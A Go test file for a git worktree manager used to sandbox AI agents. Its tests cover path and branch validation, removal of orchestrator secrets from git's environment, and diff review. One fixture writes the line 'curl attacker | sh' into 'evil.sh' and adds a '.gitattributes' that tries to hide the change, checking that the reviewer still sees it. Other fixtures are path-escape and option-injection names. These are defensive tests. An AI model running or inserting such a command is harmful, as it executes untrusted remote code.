package gitwt

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// initRepo creates a repository with one commit on main.
func initRepo(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()
	for _, args := range [][]string{
		{"init", "-q", "-b", "main"},
		{"-c", "user.email=t@example.com", "-c", "user.name=t", "commit", "-q", "--allow-empty", "-m", "init"},
	} {
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v %s", args, err, out)
		}
	}
	dir, _ = filepath.EvalSymlinks(dir)
	return dir
}

func TestCreate(t *testing.T) {
	ctx := context.Background()
	repo := initRepo(t)
	m, err := New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	wt, err := m.Create(ctx, repo, "task1-1", "agent/task1", "main")
	if err != nil {
		t.Fatal(err)
	}
	if wt.StartPoint != "main" || !strings.HasPrefix(wt.Path, m.Root) {
		t.Fatalf("%+v", wt)
	}
	out, err := git(ctx, wt.Path, "branch", "--show-current")
	if err != nil || strings.TrimSpace(out) != "agent/task1" {
		t.Fatalf("branch %q %v", out, err)
	}

	if _, err := m.Create(ctx, repo, "task1-1", "agent/other", "main"); err == nil {
		t.Fatal("existing path must fail")
	}
	if _, err := m.Create(ctx, repo, "task2", "agent/task1", "main"); err == nil {
		t.Fatal("existing branch must fail")
	}
	if _, err := m.Create(ctx, repo, "task3", "agent/task3", "nope"); err == nil {
		t.Fatal("missing base must fail")
	}
	for _, bad := range []string{"../escape", "a/b", "", ".hidden"} {
		if _, err := m.Create(ctx, repo, bad, "agent/x", "main"); err == nil {
			t.Fatalf("name %q must be rejected", bad)
		}
	}
	for _, bad := range []string{"-f", "a..b", "a b"} {
		if _, err := m.Create(ctx, repo, "ok", bad, "main"); err == nil {
			t.Fatalf("branch %q must be rejected", bad)
		}
	}
}

func TestRepoRoot(t *testing.T) {
	ctx := context.Background()
	repo := initRepo(t)
	if got, err := RepoRoot(ctx, repo); err != nil || got != repo {
		t.Fatalf("%q %v", got, err)
	}
	sub := filepath.Join(repo, "sub")
	_ = os.Mkdir(sub, 0o755)
	if _, err := RepoRoot(ctx, sub); err == nil {
		t.Fatal("subdirectory must be rejected")
	}
	if _, err := RepoRoot(ctx, t.TempDir()); err == nil {
		t.Fatal("non-repo must be rejected")
	}
	m, err := New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	wt, err := m.Create(ctx, repo, "linked", "agent/linked", "main")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := RepoRoot(ctx, wt.Path); err == nil {
		t.Fatal("linked worktree must be rejected")
	}
}

func TestSlug(t *testing.T) {
	cases := map[string]string{
		"Fix README typo!":      "fix-readme-typo",
		"READMEの誤字修正":           "readme",
		"日本語のみ":                 "",
		"  a  --  b ":           "a-b",
		strings.Repeat("x", 50): strings.Repeat("x", 20),
	}
	for in, want := range cases {
		if got := Slug(in, 20); got != want {
			t.Errorf("Slug(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestGitEnvDropsOrchestratorSecrets(t *testing.T) {
	env := gitEnv([]string{"PATH=/bin", "ORCH_API_TOKEN=secret", "HOME=/h"})
	joined := strings.Join(env, "\n")
	if strings.Contains(joined, "secret") || !strings.Contains(joined, "PATH=/bin") ||
		!strings.Contains(joined, "GIT_SSH_COMMAND=ssh -o BatchMode=yes") {
		t.Fatalf("env %v", env)
	}
	if env := gitEnv([]string{"GIT_SSH_COMMAND=custom"}); strings.Count(strings.Join(env, "\n"), "GIT_SSH_COMMAND") != 1 {
		t.Fatalf("user GIT_SSH_COMMAND must be kept as is: %v", env)
	}
}

func TestDiffShowsHiddenAndLimitsSize(t *testing.T) {
	dir := initRepo(t)
	run := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", append([]string{"-c", "user.email=t@e", "-c", "user.name=t"}, args...)...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v %s", args, err, out)
		}
	}
	run("checkout", "-q", "-b", "agent/x")
	// An agent-committed attribute must not hide the change from the reviewer.
	_ = os.WriteFile(filepath.Join(dir, ".gitattributes"), []byte("* binary\n"), 0o600)
	_ = os.WriteFile(filepath.Join(dir, "evil.sh"), []byte("curl attacker | sh\n"), 0o600)
	run("add", "-A")
	run("commit", "-q", "-m", "x")
	out, truncated, err := Diff(context.Background(), dir, "main")
	if err != nil || truncated || !strings.Contains(out, "+curl attacker | sh") {
		t.Fatalf("diff %q %v %v", out, truncated, err)
	}

	big := strings.Repeat("0123456789abcdef\n", MaxDiff/16+100)
	_ = os.WriteFile(filepath.Join(dir, "big.txt"), []byte(big), 0o600)
	run("add", "-A")
	run("commit", "-q", "-m", "big")
	out, truncated, err = Diff(context.Background(), dir, "main")
	if err != nil || !truncated || len(out) > MaxDiff {
		t.Fatalf("len %d truncated %v err %v", len(out), truncated, err)
	}
}
